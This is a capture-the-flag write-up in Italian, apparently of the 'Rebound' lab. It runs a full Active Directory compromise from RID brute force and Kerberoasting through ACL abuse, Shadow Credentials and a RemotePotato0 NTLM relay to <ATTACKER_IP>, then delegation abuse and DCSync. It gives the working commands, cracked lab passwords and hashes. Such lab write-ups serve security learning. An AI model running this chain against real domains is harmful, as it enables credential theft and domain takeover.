+++
date = '2026-11-28T18:00:00+01:00'
draft = false
title = 'Rebound Writeup IT'
+++
**Autore**: **`joy.scd01`**

**Data**: **`25/11/2026`**

![pwn.png](/images/imgs_rebound/pwn.png)

---
# Introduzione

_**Rebound**_ è un **ambiente Active Directory** classificato come **Insane**, anche se direi che la difficoltà è concentrata quasi tutta nella parte finale. Tutto fino all'ultimo tratto (**RID brute force**, il **Kerberoasting**, l'**abuso di ACL**, la tecnica per enumerare la sessione interattiva) è stato impegnativo ma mai davvero difficile; ogni passaggio aveva un segnale abbastanza chiaro che puntava al successivo. Il vero brainfuck è la parte finale, dove una **constrained delegation** volutamente rotta ti costringe a costruire un ticket forwardabile mettendo insieme pezzi che, singolarmente, non erano affatto destinati a produrne uno.

Il foothold iniziale parte dall'enumerazione degli utenti via SMB, dal cracking di un account di servizio **Kerberoastabile** e dallo sfruttamento di un path basato su una catena di appartenenze a gruppi, fino ad un attacco **Shadow Credentials** per ottenere un account con accesso WinRM. Da lì, il percorso verso la compromissione totale richiede di individuare un utente loggato e sfruttare una tecnica di **cross-session NTLM relay** per catturarne le credenziali, leggere la password **GMSA**, e infine combinare **Resource-Based Constrained Delegation (RBCD)** con un target di **constrained delegation senza protocol transition** per forgiare un ticket forwardabile e fare **DCSync**.

---
# Tecniche Utilizzate

- **RID Brute Force**
- **Password Spraying (credential reuse)**
- **AS-REP Roasting**
- **Kerberoasting**
- **BloodHound AD Mapping**
- **ACL Abuse (AddSelf / GenericAll su gruppi e OU annidate)**
- **Shadow Credentials Attack (Certipy)**
- **Local vs. Remote Session Enumeration (RunasCs)**
- **Cross-Session NTLM Relay (RemotePotato0)**
- **GMSA Password Extraction**
- **Resource-Based Constrained Delegation (RBCD) Abuse**
- **Constrained Delegation Without Protocol Transition Abuse (S4U2Self / S4U2Proxy)**
- **DCSync**

---
# Enumerazione

## nmap

Scansione iniziale su tutte le porte:

```bash
nmap -p- rebound -Pn
```

```text
PORT      STATE SERVICE
53/tcp    open  domain
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
5985/tcp  open  wsman
9389/tcp  open  adws
47001/tcp open  winrm
```

Scansione mirata con script e rilevamento servizi:

```bash
nmap -sC -sV rebound -Pn
```

```text
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-11-24 16:36:59Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: rebound.htb, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: rebound.htb, Site: Default-First-Site-Name)
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: rebound.htb, Site: Default-First-Site-Name)
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: rebound.htb, Site: Default-First-Site-Name)
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows
```

Ho aggiunto **`rebound.htb`** e **`dc01.rebound.htb`** al mio file **`/etc/hosts`**.

## Enumerazione SMB

Ho iniziato facendo un check sulle SMB shares come utente Guest:

```bash
nxc smb rebound.htb -u 'Guest' -p '' --shares
```

![smb1.png](/images/imgs_rebound/smb1.png)

```bash
smbclient \\\\rebound.htb\\Shared -U 'Guest'
```

![smb2.png](/images/imgs_rebound/smb2.png)

Niente di interessante nella share **`Shared`**.

```bash
nxc smb rebound.htb -u 'Guest' -p '' --users
```

![smb3.png](/images/imgs_rebound/smb3.png)

Nessun risultato, l'enumerazione utenti non ha portato a niente, quindi come al solito **RID brute force**:

```bash
nxc smb rebound.htb -u Guest -p '' --rid-brute
```

![rid-brute1.png](/images/imgs_rebound/rid-brute1.png)

**Nota**: _Qui ho commesso un errore che mi ha fatto perdere molto tempo. Ho inizialmente dato per scontato che gli utenti restituiti da questo primo brute force fossero gli unici presenti nel dominio, e sono rimasto bloccato per un po' senza alcun modo per progredire. Ripercorrendo i miei passi, mi sono reso conto che il range di default del brute force si ferma ad un RID inferiore a **`3382`**, e gli account interessanti stavano proprio sopra quella soglia._

![rid-brute2.png](/images/imgs_rebound/rid-brute2.png)

Ho rilanciato con un limite superiore:

```bash
nxc smb rebound.htb -u 'Guest' -p '' --rid-brute 10000
```

![rid-brute3.png](/images/imgs_rebound/rid-brute3.png)

Dopo aver ripulito l'output, avevo una lista utilizzabile di utenti:

```text
Administrator
Guest
krbtgt
ppaul
llune
fflock
jjones
mmalone
nnoon
ldap_monitor
winrm_svc
batch_runner
tbrady
```

Ho provato un **password spray** ipotizzando il **riutilizzo di password**: **`username:username`**:

```bash
nxc smb rebound.htb -u users.txt -p users.txt --continue-on-success
```

![spray_fail.png](/images/imgs_rebound/spray_fail.png)

Nessun hit. A questo punto ho spostato il mio focus su **Kerberos**.

---
# Foothold Iniziale | Attacchi Kerberos & Mapping con BloodHound

Inizialmente ho provato a fare **AS-REP Roasting** contro la lista utenti:

```bash
nxc ldap rebound.htb -u users.txt -p '' --asreproast asreproast.txt
```

![as-rep.png](/images/imgs_rebound/as-rep.png)

Questo ha restituito un hash per **`jjones`**:

```bash
hashcat jjones.hash /usr/share/wordlists/rockyou.txt
```

Non sono riuscito a craccarlo con **Hashcat**, quindi sono passato al **Kerberoasting**. Dato che **`jjones`** non richiede pre-autenticazione, ho potuto richiedere i **service ticket** per l'intera lista utenti senza bisogno di credenziali:

```bash
GetUserSPNs.py -no-preauth jjones -usersfile users.txt -dc-host <DC_IP> rebound.htb
```

![roast.png](/images/imgs_rebound/roast.png)

Questo ha restituito quattro **TGS**: per **`krbtgt`**, **`DC01$`**, **`ldap_monitor`** e **`delegator$`**. I nomi **`ldap_monitor`** e **`delegator`** hanno subito attirato la mia attenzione, quindi ho dato priorità al cracking di questi due:

```bash
hashcat ldap.hash /usr/share/wordlists/rockyou.txt
```

![cracked.png](/images/imgs_rebound/cracked.png)

**`ldap_monitor:1GR8t@$$4u`**.

```bash
nxc smb rebound.htb -u 'ldap_monitor' -p '1GR8t@$$4u'
```

![validate.png](/images/imgs_rebound/validate.png)

Una volta confermate le credenziali. Ho quindi ri-sprayato la lista utenti con questa password:

```bash
nxc smb rebound.htb -u users.txt -p '1GR8t@$$4u' --continue-on-success
```

![spray.png](/images/imgs_rebound/spray.png)

Hit per l'utente **`oorend`**:

```bash
nxc smb rebound.htb -u 'oorend' -p '1GR8t@$$4u'
```

![no-remote.png](/images/imgs_rebound/no-remote.png)

Nessun accesso remoto con questo account. Dati i due set di credenziali funzionanti e nessuna shell, per procedere, ho raccolto le informazioni e mappato il dominio con **BloodHound**:

```bash
bloodhound-python -u ldap_monitor -p '1GR8t@$$4u' -ns 10.129.232.31 -d rebound.htb -c all --zip
```

![harvest.png](/images/imgs_rebound/harvest.png)

---
# Accesso Iniziale | Due Strade

Analizzando i dati partendo da **`oorend`** ho trovato un potenziale path per l'accesso iniziale:

![hound2.png](/images/imgs_rebound/hound2.png)

- **`oorend`** ha **`AddSelf`** sul gruppo **`SERVICEMGTM`**
- **`SERVICEMGTM`** ha **`GenericAll`** sull'**OU** **`SERVICE USERS`**
- L'**OU** **`SERVICE USERS`** contiene l'account **`winrm_svc`**

Innanzitutto per interagire in modo pulito con l'autenticazione **Kerberos** fino alla fine del box, ho generato un **`krb5.conf`**:

```bash
nxc smb dc01.rebound.htb --generate-krb5-file rebound.krb5
export KRB5_CONFIG=rebound.krb5
sudo cp rebound.krb5 /etc/krb5.conf
```

![krb5.png](/images/imgs_rebound/krb5.png)

Per prima cosa ho provato ad aggiungere **`oorend`** a **`SERVICEMGTM`** usando **`pth-net`**, come descritto nella guida di **BloodHound**:

```bash
pth-net rpc group addmem "SERVICEMGTM" oorend -U "rebound.htb/oorend%1GR8t@$$4u" -S rebound.htb
```

Non funzionava, quindi ho utilizzato **BloodyAD**:

```bash
bloodyad -d rebound.htb -u oorend -p '1GR8t@$$4u' --host dc01.rebound.htb add groupMember ServiceMgmt oorend
```

![addmem.png](/images/imgs_rebound/addmem.png)

Con **`oorend`** ora membro di **`SERVICEMGTM`**, il **`GenericAll`** ereditato mi ha permesso di avere il pieno controllo sull'OU **`SERVICE USERS`**:

```bash
bloodyad -d rebound.htb -u oorend -p '1GR8t@$$4u' --host dc01.rebound.htb add genericAll 'OU=SERVICE USERS,DC=REBOUND,DC=HTB' oorend
```

![genericall.png](/images/imgs_rebound/genericall.png)

Da qui c'erano due strade per prendere il controllo di **`winrm_svc`**.

**`1.`** **La via facile** che ho evitato: resettare la password di un account di servizio è rumoroso e in ottica red teaming si dovrebbe evitare (lo dico perché attualmente mi sto preparando per l'esame CRTO):

```bash
bloodyad -d rebound.htb -u oorend -p '1GR8t@$$4u' --host dc01.rebound.htb set password winrm_svc 'Stars0%'
evil-winrm -i rebound.htb -u winrm_svc -p 'Stars0%'
```

**`2.`** **La via OPSEC-friendly**: invece di toccare la password, si può sfruttare il **`GenericAll`** per aggiungere **Shadow Credentials** a **`winrm_svc`**, tramite **Certipy**:

```bash
certipy-ad shadow auto -username oorend@rebound.htb -password '1GR8t@$$4u' -k -account winrm_svc -target dc01.rebound.htb
```

![winrm_svc_hash.png](/images/imgs_rebound/winrm_svc_hash.png)

Questo restituisce l'**NT hash** di **`winrm_svc`** senza mai toccarne la password reale:

```bash
evil-winrm -i rebound.htb -u winrm_svc -H 4469650fd892e98933b4536d2e86e512
```

```bash
type C:\Users\winrm_svc\Desktop\user.txt
```

![userf.png](/images/imgs_rebound/userf.png)

**User flag ottenuta.**

---
# Lateral Movement | Cross-Session NTLM Relay

Ho controllato chi altro avesse un profilo utente sul box.

![user.png](/images/imgs_rebound/user.png)

Tornato su **BloodHound**, ho visto che **`tbrady`** detiene **`ReadGMSAPassword`** sull'account **GMSA** **`delegator$`**.

![readgmsa.png](/images/imgs_rebound/readgmsa.png)

Ora dovevo trovare un modo per fare lateral movement verso **`tbrady`**.

Mentre enumeravo il filesystem, ho notato che diversi comandi legati alle sessioni lanciati dalla shell WinRM fallivano.

![session_error.png](/images/imgs_rebound/session_error.png)

Il motivo è che una sessione WinRM è un **logon di rete**, e diverse API di enumerazione sessioni (**`tasklist`**, **`query user`**, ecc.) rifiutano di restituire informazioni utili su un logon di rete. La soluzione è lanciare un nuovo processo sotto un tipo di logon che Windows tratta come locale, che è esattamente ciò che mi ha permesso di fare **RunasCs**:

- https://github.com/antonioCoco/RunasCs

```powershell
cd C:\Users\<username>\AppData\Local\
upload RunasCs.exe
.\RunasCs.exe x x tasklist -l 9
```

![tasklist.png](/images/imgs_rebound/tasklist.png)

Con una sessione locale, ho notato session ids impostati a **`1`**, il che significa che un utente interattivo era loggato. L'ho confermato con:

```powershell
.\RunasCs.exe x x "query user" -l 9
```

![active_session.png](/images/imgs_rebound/active_session.png)

**`tbrady`** era attivamente loggato sul box.

## Cross-Session Attack

Mi serviva un modo per catturare le credenziali di quella sessione. Googlando ho trovato una tecnica che non avevo mai usato prima, **"Cross Session Attack"**, descritta qui:

- https://www.safebreach.com/blog/remotepotato0-a-complex-active-directory-attack/

**Nota**: _In breve, questo attacco sfrutta la risoluzione **DCOM/OXID**: innescando un'attivazione **DCOM** sul box, puoi forzare qualunque sessione sia attualmente loggata interattivamente a tentare un'autenticazione **NTLM** verso un endpoint controllato dall'attaccante._

**RemotePotato0**:
- https://github.com/antonioCoco/RemotePotato0

```powershell
upload RemotePotato0.exe
```

```bash
sudo socat -v TCP-LISTEN:135,fork,reuseaddr TCP:<ATTACKER_IP>:22667
```

```powershell
.\RemotePotato0.exe -m 2 -s 1 -x <ATTACKER_IP> -p 22667
```

![cross-session-attack.png](/images/imgs_rebound/cross-session-attack.png)

Questo ha catturato l'**NTLMv2 hash** per **`tbrady`**:

```bash
hashcat tbrady.hash /usr/share/wordlists/rockyou.txt
```

![cracked2.png](/images/imgs_rebound/cracked2.png)

A questo punto ho estratto direttamente l'**hash NTLM** della **GMSA**:

```bash
nxc ldap rebound.htb -u tbrady -p <tbrady_password> --gmsa -k
```

![gmsapass.png](/images/imgs_rebound/gmsapass.png)

---
# Privilege Escalation | Abuso della Constrained Delegation

Da qui in poi le cose si fanno davvero complesse. 

Il nome **`delegator$`** era un forte indizio sul suo ruolo nella delegation, e **BloodHound** lo ha confermato:

- **SPN**: **`browser/dc01.rebound.htb`**

![hound4.png](/images/imgs_rebound/hound4.png)

- **`AllowedToDelegate`: `http/dc01.rebound.htb`**
- **Nessuna unconstrained delegation**

![hound3.png](/images/imgs_rebound/hound3.png)

Quindi **`delegator$`** ha **constrained delegation**, limitata a **`http/dc01.rebound.htb`**. Ho provato subito la strada più ovvia, impersonando **`Administrator`**:

```bash
getST.py -spn http/dc01.rebound.htb -impersonate administrator 'rebound.htb/delegator$' -hashes :<delegator_hash>
```

![rbcd_error.png](/images/imgs_rebound/rbcd_error.png)

La richiesta è fallita nella fase **S4U2Proxy**; ispezionando il ticket intermedio **`-self`** ho confermato che mancava il flag **`forwardable`**, il che significa che **`delegator$`** è configurato **senza protocol transition**. In più, **`Administrator`** ha il flag **`NOT_DELEGATED`** impostato, il che lo rende comunque un vicolo cieco per la delegation.

![false_ticket.png](/images/imgs_rebound/false_ticket.png)

Questa distinzione (senza protocol transition) conta molto:

- Senza protocol transition, **`delegator$`** può comunque eseguire **S4U2Self** per ottenere un **service ticket** verso se stesso per conto di un altro utente.
- Ma quel self-ticket **non è forwardabile**.
- **S4U2Proxy** richiede un ticket forwardabile come input per richiedere un ticket verso l'SPN finale (**`http/dc01.rebound.htb`**)
- Senza un ticket forwardabile, il **KDC** rifiuta la richiesta **S4U2Proxy** con **`KDC_ERR_BADOPTION`**

Ciò di cui avevo davvero bisogno era un ticket **forwardabile** per un account macchina, da poter poi dare in pasto alla constrained delegation di **`delegator$`**. La **RBCD** era il modo per ottenerne uno: dando ad un account in grado di richiedere **service ticket** (in questo caso **`ldap_monitor`**, che già controllo) il diritto di agire per conto di altre identità *verso* **`delegator$`**, potevo usarlo come sorgente di un ticket forwardabile.

```bash
rbcd.py 'rebound.htb/delegator$' -hashes :d2aa7d18a9385acf5397ac89b3826b42 -k -delegate-from ldap_monitor -delegate-to 'delegator$' -action write -dc-ip dc01.rebound.htb -use-ldaps
```

Con **`msDS-AllowedToActOnBehalfOfOtherIdentity`** su **`delegator$`** ora puntato a **`ldap_monitor`**, **`ldap_monitor`** può richiedere ticket **S4U2Proxy** forwardabili verso qualunque SPN ospitato da **`delegator$`**, incluso **`browser/dc01.rebound.htb`**, (proprio l'SPN di **`delegator$`**). Dato che **`Administrator`** non può essere impersonato, ho impersonato **`DC01$`** al suo posto:

```bash
getST.py 'rebound.htb/ldap_monitor:1GR8t@$$4u' -spn browser/dc01.rebound.htb -impersonate DC01$
```

![dc01ticket.png](/images/imgs_rebound/dc01ticket.png)

Potevo ora usare questo ticket per la constrained delegation (senza protocol transition) di **`delegator$`** verso il suo target consentito, **`http/dc01.rebound.htb`**:

```bash
getST.py -spn 'http/dc01.rebound.htb' -impersonate 'DC01$' 'rebound.htb/delegator$' -hashes :<delegator_hash> -additional-ticket 'DC01$@browser_dc01.rebound.htb@REBOUND.HTB.ccache'
```

![true-ticket.png](/images/imgs_rebound/true-ticket.png)

Questo mi ha finalmente dato un ticket utilizzabile che impersonava **`DC01$`** verso **`http/dc01.rebound.htb`**:

```bash
export KRB5CCNAME='DC01$@http_dc01.rebound.htb@REBOUND.HTB.ccache'
```

Da qui, **DCSync** immediato:

```bash
secretsdump.py -k -no-pass -just-dc-ntlm dc01.rebound.htb
```

![dcsync.png](/images/imgs_rebound/dcsync.png)

Questo ha dumpato l'**NTLM hash** di **Administrator**:

```bash
evil-winrm -i rebound.htb -H <administrator_hash>
```

```bash
type C:\Users\Administrator\Desktop\root.txt
```

![rootf.png](/images/imgs_rebound/rootf.png)

**Root flag.**

---
# Considerazioni Finali

_**Rebound**_ si guadagna il suo rating **Insane** quasi interamente nell'ultimo atto. Fino a quel punto nulla mi è sembrato particolarmente difficile (**RID brute forcing**, **Kerberoasting**, **abuso di ACL su gruppi annidati**, lettura di **GMSA** sono tutte cose che ho già fatto parecchie volte su altri box), e ogni passaggio aveva un segnale che puntava dritto al successivo. Invece la catena di delegation finale è tutto un altro discorso: anche se nessun passaggio è troppo esotico di per sé, capire esattamente quale combinazione ti porti oltre la restrizione messa lì apposta per bloccare la strada ovvia (niente protocol transition, **`NOT_DELEGATED`** su Administrator) fa perdere per davvero la sanità mentale.

Ho trovato l'attacco **cross-session NTLM relay** tramite **RemotePotato0** molto interessante, una tecnica che non avevo mai utilizzato. Dimostra bene come "solo una shell a basso privilegio" possa comunque avere i suoi margini di manovra su altri utenti.

**Fonti**:

- **RemotePotato0 (Cross Session Attack) | https://www.safebreach.com/blog/remotepotato0-a-complex-active-directory-attack/**
- **RemotePotato0 | https://github.com/antonioCoco/RemotePotato0**
- **RunasCs.exe | https://github.com/antonioCoco/RunasCs**

---

![badge.jpeg](/images/imgs_rebound/badge.jpeg)